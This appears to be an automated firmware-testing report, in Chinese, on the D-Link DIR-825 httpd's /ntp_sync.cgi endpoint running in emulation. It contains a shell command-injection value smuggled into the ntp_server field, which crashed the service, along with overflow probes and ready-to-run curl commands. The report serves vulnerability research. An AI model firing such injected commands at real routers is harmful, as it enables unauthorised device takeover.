# 动态验证（待人工复核）

- 目标：`/home/vboxuser/dir825-rootfs-clean-20261228e/sbin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 2 · `sub_414134` → system[ci]

- 结论：**动态崩溃**
- 源：get_cgi(ntp_server) · via `v9` · 端点 `/ntp_sync.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `ntp_server` = `x'$(echo x>mdf14489b35)'` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/ntp_sync.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "ntp_server=x%27%24%28echo%20x%3Emdf14489b35%29%27"
```

## 链 0 · `sub_414134` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：get_cgi(ntp_server) · via `v4` · 端点 `/ntp_sync.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `ntp_server` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/ntp_sync.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "ntp_server=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

